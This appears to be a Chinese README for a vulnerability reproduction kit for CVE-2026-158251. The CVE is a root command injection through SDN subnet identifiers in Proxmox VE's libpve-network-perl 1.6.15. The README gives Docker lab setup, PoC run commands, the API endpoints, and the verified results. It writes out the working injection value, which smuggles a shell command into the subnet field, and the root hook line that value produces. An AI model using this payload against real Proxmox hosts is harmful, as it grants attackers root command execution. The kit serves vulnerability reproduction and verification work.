# Proxmox VE SDN（libpve-network-perl）1.6.15 —— CVE-2026-158251 复现交付

本目录是 CVE-2026-158251（Proxmox VE SDN 子网标识符解析不一致导致 ifupdown2 钩子命令注入、
root 命令执行，CWE-78）的复现交付物：一键可跑的 Docker 复现环境 + PoC + 抓包证据 + 报告。

- 逐条判定与证据：`REPORT-CVE-2026-158251.md`
- 交付契约：`MANIFEST.json`
- PoC：`poc/cve-2026-158251.py`
- 抓包：`evidence/CVE-2026-158251.pcap`（校验 `evidence/SHA256SUMS`，溯源 `evidence/MAP.tsv`）
- 扩展检索记录：`docs/CVE-2026-158251-nvd-candidates.md`（本次无扩展候选）

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-158251 | PASS | 76 | evidence/CVE-2026-158251.pcap | poc/cve-2026-158251.py | REPORT-CVE-2026-158251.md | subnet param "x';id>pwn_RV_74b7231ef306174573a21661;#-192.0.2.0-24" accepted (HTTP 200) -> cidr "x';id>pwn_RV_74b7231ef306174573a21661;#/192.0.2.0" -> hook "iptables -t nat -A POSTROUTING -s 'x';id>pwn_RV_74b7231ef306174573a21661;#/192.0.2.0' -o vmbr0 -j MASQUERADE" -> marker pwn_RV_74b7231ef306174573a21661 content 'uid=0(root) gid=0(root) groups=0(root)'; control with 192.0.2.0/24 created no marker |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 1. 导入与启动

镜像 tar 在交付目录顶层，**校验和以 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为准**
（交付目录不保留 `.tar.sha256` 伴生文件）：

```bash
sha256sum *.tar            # 与 MANIFEST.json 的 image.tar_sha256 对比
docker load -i pve-network_1.6.15.tar
docker run -d --name pve-sdn-repro -p 127.0.0.1:18006:8006 pve-network:1.6.15
```

- 镜像内服务端口：**8006**（容器内 HTTP，模拟 PVE SDN 子网 API + SDN apply）。
- 不需要 `--privileged`、`--cap-add`、`--device`、`--network host`。
- 只需把端口映射到 `127.0.0.1`（下面示例用宿主端口 18006；换端口时 PoC 的 `--port` 随之改）。
- 容器内进程以 root 运行，用于模拟 PVE 主机上以 root 生成并执行 ifupdown2 钩子的语义，
  **只在本机回环上做漏洞复现用，不要暴露到公网/不可信网络**。

## 2. 复现命令

```bash
# 对照 + 触发（PoC 末行应为 REPRO_VERDICT: PASS ...）
REPRO_NONCE=RV-manual00000000 python3 poc/cve-2026-158251.py --target 127.0.0.1 --port 18006
```

带抓包与清单回写的一体化验证（`$KIT` = vul 插件的 `kit/` 目录）：

```bash
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-158251.py \
    --target 127.0.0.1:18006 --cve CVE-2026-158251 \
    --capture-port 18006 --update-manifest
bash "$KIT/scripts/delivery-check.sh" "$PWD"
```

收尾：`docker rm -f pve-sdn-repro`

## 3. HTTP 接口（复现环境）

| 方法 | 路径 | 说明 |
|---|---|---|
| POST | `/api2/json/sdn/subnets` | 表单 `subnet=<pve-sdn-subnet-id>&vnet=vn1&snat=1`，等价 API2 create + SDN apply |
| POST | `/api2/json/sdn/apply` | 重新生成 `/etc/network/interfaces.d/sdn` 并执行钩子 |
| POST | `/api2/json/sdn/reset` | 清空 subnet 配置与钩子产物，恢复初始 zone/vnet 配置 |
| GET | `/api2/json/sdn/state` | 当前 zones/vnets/subnets 配置与生成的 interfaces 片段 |
| GET | `/api2/json/sdn/artifacts?name=<file>` | 读取 `/run/pvesdnharness` 下由钩子命令产生的文件 |

预置配置：zone `zone1`（`simple` + `dedicated-vrf`）、vnet `vn1`（zone `zone1`）、
上行接口 `/etc/network/interfaces` 里 `vmbr0`（`vrf vrf_zone1`）。

## 4. 已验证的现象（详见报告 §6/§7）

| 步骤 | `subnet` 参数 | 结果 |
|---|---|---|
| 对照 A | `not-a-subnet-xyz` | HTTP 400 `value does not look like a valid CIDR network` |
| 对照 B | `192.0.2.0/24` | HTTP 200，钩子 `-s '192.0.2.0/24'` 引号完整，无标记文件 |
| 触发 | `x';id>pwn_<nonce>;#-192.0.2.0-24` | HTTP 200，钩子 `-s 'x';id>pwn_<nonce>;#/192.0.2.0'`，标记内容 `uid=0(root)` |

## 5. 环境说明与已知差异

- 镜像内是**未改动的 pve-network 1.6.15 源码**（`git archive 024540f`，位于 `/opt/pve-network`），
  加上 pve-common 纯 Perl 支持模块与 `/opt/stubs` 的集群/权限/Rust 绑定桩
  （`PVE::Cluster` 用 `/etc/pve` 目录替代 pmxcfs）。解析与配置生成逻辑均为真实上游代码。
- 容器内没有 `iptables`、没有 `CAP_NET_ADMIN`：钩子里第一条 `iptables …` 报 `not found`，
  harness 只执行生成的 `up/post-up/post-down` 钩子行（不配置链路/VRF）。注入的命令在 `;` 之后，
  仍以 root 执行 —— 这正是漏洞点。
- 未运行真实 `ifupdown2`，按其行为把钩子行交给 `/bin/sh -c` 执行（详见报告 §4 第 4 点）。
- 镜像 tag 为 `pve-network:1.6.15`；同镜像另有一个带内部命名空间前缀的别名 tag，交付件不引用它。
- 复现结论以 `repro-verify.sh` 的动态验证为准，结构门禁以 `delivery-check.sh` 为准。
